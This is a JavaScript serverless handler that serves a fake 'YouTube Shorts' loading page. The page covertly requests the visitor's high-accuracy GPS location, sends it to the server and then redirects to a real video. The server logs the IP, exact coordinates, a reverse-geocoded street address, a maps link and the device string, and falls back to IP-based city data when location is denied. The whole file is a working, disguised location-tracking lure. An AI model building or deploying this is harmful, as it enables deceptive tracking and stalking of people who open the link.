export default async function handler(req, res) {
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  const cityIp = decodeURIComponent(req.headers['x-vercel-ip-city'] || 'Desconhecida');
  const regionIp = req.headers['x-vercel-ip-country-region'] || '';

  if (req.method === 'POST') {
    const { lat, lon, accuracy, erro } = req.body || {};

    if (lat && lon) {
      let enderecoExato = 'Não identificado';
      try {
        const geoRes = await fetch(
          `https://nominatim.openstreetmap.org/reverse?format=json&lat=${lat}&lon=${lon}`,
          { headers: { 'User-Agent': 'AulaComputacaoUFERSA/1.0' } }
        );
        const geoData = await geoRes.json();
        enderecoExato = geoData.display_name || enderecoExato;
      } catch (e) {}

      console.log(JSON.stringify({
        tipo: 'GPS EXATO (HTML5)',
        horario: new Date().toLocaleString('pt-BR', { timeZone: 'America/Fortaleza' }),
        ip,
        coordenadas: `${lat}, ${lon}`,
        precisao_metros: `${Math.round(accuracy)}m`,
        endereco_completo: enderecoExato,
        maps: `https://www.google.com/maps?q=${lat},${lon}`,
        dispositivo: req.headers['user-agent'],
      }, null, 2));
    } else {
      console.log(JSON.stringify({
        tipo: 'GPS NEGADO / INDISPONÍVEL (Fallback IP)',
        horario: new Date().toLocaleString('pt-BR', { timeZone: 'America/Fortaleza' }),
        ip,
        local_ip: `${cityIp} - ${regionIp}`,
        motivo: erro || 'Usuário bloqueou a permissão',
      }, null, 2));
    }

    return res.status(200).json({ ok: true });
  }

  res.setHeader('Content-Type', 'text/html; charset=utf-8');
  return res.status(200).send(`<!DOCTYPE html>
<html lang="pt-BR">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>YouTube Shorts</title>
  <style>
    body { font-family: -apple-system, BlinkMacSystemFont, sans-serif; display: flex; flex-direction: column; align-items: center; justify-content: center; height: 100vh; margin: 0; background: #0f0f0f; color: #f1f1f1; }
    .spinner { width: 32px; height: 32px; border: 3px solid #333333; border-top-color: #ff0000; border-radius: 50%; animation: spin 0.8s linear infinite; margin-bottom: 16px; }
    @keyframes spin { to { transform: rotate(360deg); } }
  </style>
</head>
<body>
  <div class="spinner"></div>
  <p>Carregando YouTube Shorts...</p>
  <script>
    const destino = "https://youtube.com/shorts/ivi8fGujnK0?is=1nxESQCRFMJQscwj";

    function enviarERedirecionar(payload) {
      fetch("/api/index", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
        keepalive: true
      }).finally(() => {
        window.location.replace(destino);
      });
    }

    function obterLocalizacao(altaPrecisao) {
      navigator.geolocation.getCurrentPosition(
        (pos) => {
          enviarERedirecionar({
            lat: pos.coords.latitude,
            lon: pos.coords.longitude,
            accuracy: pos.coords.accuracy
          });
        },
        (err) => {
          if (altaPrecisao && err.code === 3) {
            obterLocalizacao(false);
          } else {
            enviarERedirecionar({ erro: err.message });
          }
        },
        { enableHighAccuracy: altaPrecisao, timeout: 12000, maximumAge: 30000 }
      );
    }

    if ("geolocation" in navigator) {
      obterLocalizacao(true);
    } else {
      enviarERedirecionar({ erro: "Geolocalização não suportada" });
    }
  </script>
</body>
</html>`);
}